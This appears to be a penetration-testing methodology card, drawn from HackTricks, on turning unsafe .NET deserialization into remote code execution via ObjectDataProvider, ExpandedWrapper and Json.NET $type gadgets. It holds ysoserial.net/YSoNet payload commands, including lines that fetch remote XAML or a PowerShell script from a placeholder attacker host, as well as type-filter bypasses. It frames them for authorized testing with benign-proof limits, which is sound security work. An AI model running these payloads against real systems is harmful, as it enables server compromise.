# .NET Deserialization: ObjectDataProvider / ExpandedWrapper / Json.NET

`pentesting-web/deserialization/basic-.net-deserialization-objectdataprovider-gadgets-expandedwrapper-and-json.net.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/deserialization/basic-.net-deserialization-objectdataprovider-gadgets-expandedwrapper-and-json.net.md)

> Unsafe .NET deserialization is driven to RCE using the WPF ObjectDataProvider gadget (invokes an arbitrary method with controlled args on type reconstruction), wrapped with ExpandedWrapper and delivered through type-aware serializers (Json.NET TypeNameHandling, XmlSerializer, BinaryFormatter, SoapFormatter).

## Fire when you see (fingerprints)
- ASP.NET / .NET backend (X-AspNet-Version, X-Powered-By: ASP.NET, __VIEWSTATE, .aspx, Windows server)
- Deserializers accepting attacker type metadata: Json.NET with TypeNameHandling Auto/Objects/All ($type keys in JSON), XmlSerializer with Type.GetType(attackerType), BinaryFormatter/SoapFormatter/NetDataContractSerializer/LosFormatter
- WPF/desktop-enabled runtime (PresentationFramework.dll available) — needed for ObjectDataProvider
- Specific sinks: DotNetNuke DNNPersonalization cookie, Sitecore convertToRuntimeHtml/Base64ToObject, WSUS on TCP 8530/8531 (GetCookie/ReportingWebService)
- ViewState / base64 serialized blobs reaching a deserialize call


## Test Plan
> Senior-tester execution order for this class. Each case — *trigger* (precondition/observable to confirm first) · *do* (exact action/payload) · *expect* (the signal that means susceptible) · *→* pass/fail routing · floor note where a rung is dangerous. This plan is the executable overlay; the Detection/Exploitation/Payloads sections below are its reference. The card feeds hypotheses — prove on-target and pass the 8-gate before it is a finding.
> FLOOR for this class: RCE is the ceiling but confirm it with a benign OUT-OF-BAND beacon (DNS/HTTP to a listener you own) or one read-only command — never `calc`/destructive payloads, never persistence, lateral movement, or data exfil beyond a proof token. Operator fires.

**P0 · Precondition & trigger-confirm**
- [P0.1] *do:* confirm a .NET stack — `X-AspNet-Version` / `X-Powered-By: ASP.NET` / `__VIEWSTATE` / `.aspx` / Windows — AND a deserializer that honors attacker type metadata: Json.NET with `TypeNameHandling` != None (`$type` keys), XmlSerializer with `Type.GetType(attackerType)`, or BinaryFormatter/SoapFormatter/NetDataContractSerializer/LosFormatter · *expect:* one such sink on-target · *→* pass: P1 · fail: fixed-DTO deserialize ignoring type info (ObjectDataProvider cannot fire) → class not present, stop.
- [P0.2] controlled session; proxy on; stand up an OOB listener you own (DNS + HTTP collaborator); baseline the candidate request carrying the serialized / base64 / `$type` / ViewState blob. Note whether the WPF runtime (`PresentationFramework.dll`) is present — required for ObjectDataProvider.

**P1 · Surface mapping**
- [P1.1] Json.NET endpoints — JSON bodies accepting a `$type` key with `TypeNameHandling` Auto/Objects/All and no restrictive `SerializationBinder`.
- [P1.2] ViewState / base64 serialized blobs reaching a deserialize call; XmlSerializer with `Type.GetType(attackerType)` (the ExpandedWrapper pattern).
- [P1.3] Known product sinks if fingerprinted — DotNetNuke `DNNPersonalization` cookie, Sitecore `convertToRuntimeHtml`/`EditHtml.aspx`/`FixHtml.aspx?hdl=`, WSUS on TCP 8530/8531 (`GetCookie`/`ReportingWebService`).

**P2 · Detection probes**
- [P2.1] *trigger:* Json.NET endpoint (P1.1) · *do:* inject a benign `$type` naming a simple known type and observe type-resolution behavior · *expect:* server honors `$type` (a type-load error naming your type, or a behavior delta) = `TypeNameHandling` on and no binder · *→* pass: P3 · fail: `$type` ignored, next probe.
- [P2.2] *trigger:* a serialized/base64/XML blob (P1.2) · *do:* identify the serializer from the blob shape; where you hold the binary, confirm the gadget path in dnSpy (ObjectDataProvider `MethodName`→`Refresh`→`BeginQuery`→`QueryWorker`→`InvokeMethodOnInstance`, see the Diagrams-to-review images) · *expect:* a type-aware serializer with an unfiltered deserialize = gadget-reachable · *→* pass: P3 · fail: binder/allow-list blocks types, next probe.
- [P2.3] *trigger:* a product fingerprint (P1.3) · *do:* probe the specific sink — `DNNPersonalization` cookie present, `EditHtml`/`FixHtml?hdl=` reachable, 8530/8531 open · *expect:* sink reachable pre-auth · *→* pass: P3 · fail: not reachable, stop that path.

**P3 · Confirmation**
- [P3.1] *do:* the deterministic OOB-exec confirm — build an ObjectDataProvider/ExpandedWrapper payload for the matched serializer (ysoserial.net / YSoNet, see Payloads) whose command is a benign callback to your listener — e.g. `nslookup <token>.<collab>`, or `ObjectDataProvider --xamlurl http://<collab>/o.xaml`, or `PSObject "Invoke-WebRequest http://<collab>"` — and baseline it against a malformed/typeless blob · *expect:* an OOB DNS/HTTP hit from the target to your listener on the gadget payload ONLY = deserialization reached a method-invoke sink (RCE-capable) · *→* pass: P4. Floor: benign beacon only; operator fires; no shell, file-write, or persistence.

**P4 · Exploitation ladder**
- [P4.1] *do:* single benign-command proof — run one innocuous read-only command (`whoami`/`hostname`) and exfil its output over the same OOB channel; where you control the host, corroborate with process lineage (`w3wp.exe`/`wsusservice.exe`→`cmd.exe`→`powershell.exe`) · *expect:* command output / lineage proving exec as the app identity (e.g. NT AUTHORITY\\SYSTEM for WSUS) · STOP. Floor: one read-only command, no persistence/lateral/exfil beyond the proof token.

**P5 · Escalation & chaining**
- [P5.1] name ceiling + chains — BinaryFormatter chains (TypeConfuseDelegate) for the Sitecore `Base64ToObject` sink; ActivitySurrogateSelector to bypass .NET ≥4.8 type-filtering, and the AxHost two-stage / RESX→`XamlReader.Parse` paths (STUDY-only, do not weaponize past the benign proof); WSUS→SYSTEM (CVE-2025-59287); pivot to the Java-deserialization sibling card on a mixed stack. Ceiling = demonstrated code-exec as the app identity; do NOT claim SYSTEM/domain unless shown on a host you control. Floor: AxHost/ActivitySurrogate and anything lateral = reference-only unless the engagement authorizes an isolated lab.

**P6 · Validation (8-gate) & evidence**
- [P6.1] capture: baseline (typeless/malformed blob → benign error) vs the single changed variable (gadget payload), the raw request, the OOB callback log with your unique token, timestamp correlation, the exact ysoserial/YSoNet command used, screenshot/HAR. Run the 8-gate — enforce no-destruction (benign beacon / read-only cmd only) and honest-severity = demonstrated exec identity, not an imagined SYSTEM. Root cause: named serializer + `TypeNameHandling`/missing binder.

**P7 · Write-back**
- record confirmed (serializer + sink + OOB proof) / refuted (fixed-DTO deserialize, binder blocks types, `TypeNameHandling=None`) / blocked-by-control (WAF strips `$type`, .NET 9 removed BinaryFormatter) with evidence ref to card results + memory; note which serializer and gadget fired. Refutations are first-class.


## Validator

> Discovery ≠ validation (`methodology/VALIDATORS.md`). The finder proposes; a clean-context validator observes this oracle on a replay. The finder never sets `confirmed` or severity.

- **Oracle (signal = real):** one unique-token OOB callback (DNS/HTTP) from the target to the operator collector, fired by the gadget payload ONLY and absent on a typeless/malformed-blob baseline — proof that deserialization reached the ObjectDataProvider method-invoke sink. Blind is still confirmed by the callback.
- **Success shapes:** per-serializer gadget delivery — Json.NET `$type` (TypeNameHandling Auto/Objects/All), XmlSerializer+`ExpandedWrapper` (Type.GetType), BinaryFormatter/SoapFormatter/NetDataContractSerializer/LosFormatter (TypeConfuseDelegate/ActivitySurrogateSelector/ObjectDataProvider); OOB vector `nslookup <token>.<collab>` / `--xamlurl http://<collab>/o.xaml` / PSObject `Invoke-WebRequest http://<collab>`. Windows exec-output set (.NET/WPF is Windows-dominant): `whoami`→`DOMAIN\user`, WSUS→`NT AUTHORITY\SYSTEM`, process lineage `w3wp.exe`/`wsusservice.exe`→`cmd.exe`→`powershell.exe`. A shape missing here is how a real Windows-worker hit gets logged as a failure.
- **Benign proof (floor):** one OOB token on the gadget payload, baselined against a typeless blob; then at most one read-only command (`whoami`/`hostname`) over the same channel. Never `calc`/destructive, no shell, no file-write beyond the proof, no persistence/lateral.
- **Severity:** set by the oracle from demonstrated reach via `methodology/SEVERITY-RUBRIC.md` (precondition recorded separately from impact). Anchor: Critical — server code execution as the app identity (WSUS → `NT AUTHORITY\SYSTEM`); precondition auth varies by sink (DNN/WSUS unauth · Sitecore authed-admin), recorded, never silently discounted.
- **Fallback:** clean deterministic oracle (OOB callback / per-OS command output).

**Dedup:** per-input · key = each deserialization sink that honors attacker type metadata (host + route-template + serializer/param) is its own finding (`methodology/FINDING-LIFECYCLE.md §4`)


## Detection
- Identify the serializer and whether it honors attacker-controlled type metadata; if sink deserializes into a fixed DTO ignoring type info, ObjectDataProvider will not fire
- Json.NET prereq check: attacker-controlled JSON + TypeNameHandling != None + no restrictive SerializationBinder/ISerializationBinder
- Inspect gadget class with dnSpy (PresentationFramework.dll System.Windows.Data.ObjectDataProvider) to confirm MethodName->Refresh->BeginQuery->QueryWorker->InvokeMethodOnInstance path
- WSUS: scan TCP 8530/8531; treat any pre-auth serialized blob to WSUS web methods as a BinaryFormatter/SoapFormatter sink
- Confirm RCE via process lineage e.g. w3wp.exe/wsusservice.exe -> cmd.exe -> powershell.exe


## Exploitation
- ObjectDataProvider: set ObjectType/ObjectInstance, MethodParameters, MethodName='Start' on Process -> executes during deserialization (calc.exe PoC)
- ExpandedWrapper<Process,ObjectDataProvider> lets a serializer materialize ObjectDataProvider in ProjectedProperty0 when only a root type is attacker-chosen (XmlSerializer + Type.GetType pattern)
- Json.NET: $type gadget {'$type':'...ObjectDataProvider...','MethodName':'Start','MethodParameters':{'$type':'...ArrayList...','$values':['cmd','/c calc.exe']},'ObjectInstance':{'$type':'...Process...'}}
- DotNetNuke: ExpandedWrapper XML in DNNPersonalization cookie, FileSystemUtils.WriteFile via MethodName/MethodParameters
- Sitecore: EditHtml.aspx loads HTML with <dummy id='X_inner' value='BASE64_BINARYFORMATTER'>, FixHtml.aspx?hdl= triggers Base64ToObject->BinaryFormatter.Deserialize
- WSUS CVE-2025-59287: unauth AuthorizationCookie (BinaryFormatter) / ReportingWebService (SoapFormatter) -> SYSTEM


## Escalation
- Any BinaryFormatter chain returning a string works for the Sitecore sink; side-effects run during deserialization
- WSUS -> code execution as NT AUTHORITY\SYSTEM
- AxHost+State + ActivitySurrogateSelector two-stage: first resource disables the security check (wrapped in try/catch), second loads embedded PE assembly into process
- RESX unsafe deserialization: ResXResourceSet(string) -> base64 serialized object -> BinaryFormatter -> TypeConfuseDelegate -> XamlReader.Parse(attacker XAML)
- TypeConfuseDelegate reused post-loader via CrossAppDomainDelegate + reflection on MulticastDelegate._invocationList + AppDomain.DoCallBack in isolated domain


## Bypasses
- ActivitySurrogateSelector bypasses .NET >=4.8 type-filtering and invokes a constructor / compiles C# on the fly
- DataSetOldBehaviour fakes assembly with --spoofedAssembly to instantiate arbitrary types via legacy DataSet XML
- ObjectDataProvider reusable beyond Json.NET: YSoNet supports XmlSerializer(2), JavaScriptSerializer, Xaml(4), DataContractSerializer(2), --xamlurl remote XAML
- BinaryFormatter cannot be made safe even if a binder blocks one known gadget (MS removed it in .NET 9; pattern targets legacy .NET Framework 4.x)


## Payloads
```
ysoserial.exe -g ObjectDataProvider -f Json.Net -c "calc.exe"
ysonet.exe TypeConfuseDelegate "calc.exe" > payload.bin
ysonet.exe ActivitySurrogateSelectorFromFile ExploitClass.cs;System.Windows.Forms.dll > payload.dat
ysonet.exe -g BaseActivationFactory -f Json.NET -c "C:\Temp\poc.dll" > payload.json
ysonet.exe ObjectDataProvider --xamlurl http://attacker/o.xaml > payload.xaml
ysonet.exe PSObject "Invoke-WebRequest http://attacker/evil.ps1" > psobj.bin (CVE-2017-8565)
ExpandedWrapper`2 XML with ProjectedProperty0/MethodName=WriteFile for DNNPersonalization cookie
```


## Tools
- ysoserial.net (pwntester)
- YSoNet (irsdl) — adds XAML/xamlurl, GetterCompilerResults, BaseActivationFactory, DataSetOldBehaviour
- dnSpy (gadget inspection)
- JsonSerializerSettings TypeNameHandling (test harness)


## Notes
- Gadget chains in YSoNet: TypeConfuseDelegate, ActivitySurrogateSelector, DataSetOldBehaviour, GetterCompilerResults (.NET >5 WPF), BaseActivationFactory (.NET 5/6/7 WPF), ObjectDataProvider, PSObject
- ObjectDataProvider is a WPF gadget (PresentationFramework.dll) — common on Windows/.NET Framework/desktop, rare in minimal ASP.NET Core
- All YSoNet payloads write to stdout by default for easy piping into ViewState/base64/HTTP tooling
- CVE refs: CVE-2017-9822 (DotNetNuke), CVE-2017-8565 (PSObject), CVE-2025-59287 (WSUS)


## Diagrams to review (not in text)
- `../../images/image (427).png` — dnSpy view of ObjectDataProvider MethodName setter in PresentationFramework.dll — look for the property setter calling base.Refresh()
  https://raw.githubusercontent.com/HackTricks-wiki/hacktricks/master/src/images/image (427).png
- `../../images/image (319).png` — dnSpy showing MethodName setter -> base.Refresh() call path
  https://raw.githubusercontent.com/HackTricks-wiki/hacktricks/master/src/images/image (319).png
- `../../images/image (345).png` — dnSpy showing ObjectDataProvider's overridden BeginQuery implementation
  https://raw.githubusercontent.com/HackTricks-wiki/hacktricks/master/src/images/image (345).png
- `../../images/image (596).png` — dnSpy showing QueryWorker calling this.InvokeMethodOnInstance(out ex) where the configured method is invoked — the actual execution point
  https://raw.githubusercontent.com/HackTricks-wiki/hacktricks/master/src/images/image (596).png


## Related
- basic-java-deserialization-objectinputstream-readobject.md
- network-services-pentesting/pentesting-web/sitecore/README.md
- dll-hijacking (signed AppDomainManager configuration gadget)
